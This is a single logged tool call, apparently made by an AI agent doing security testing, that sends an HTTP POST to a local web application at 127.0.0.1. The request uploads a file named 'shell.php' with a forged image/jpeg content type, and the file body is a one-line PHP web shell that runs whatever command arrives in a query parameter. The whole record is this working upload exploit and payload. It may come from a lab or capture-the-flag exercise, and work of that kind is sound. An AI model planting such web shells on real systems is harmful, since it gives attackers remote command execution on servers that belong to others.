# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"--WebKitFormBoundary\r\nContent-Disposition: form-data; name=\"userfile\"; filename=\"shell.php\"\r\nContent-Type: image/jpeg\r\n\r\n\u003c?php system($_GET['c']); ?\u003e\r\n--WebKitFormBoundary--\r\n","content-type":"multipart/form-data; boundary=WebKitFormBoundary","method":"POST","save-packet":true,"url":"http://127.0.0.1:32839/index.php"},"identifier":"upload_php_shell"}
```

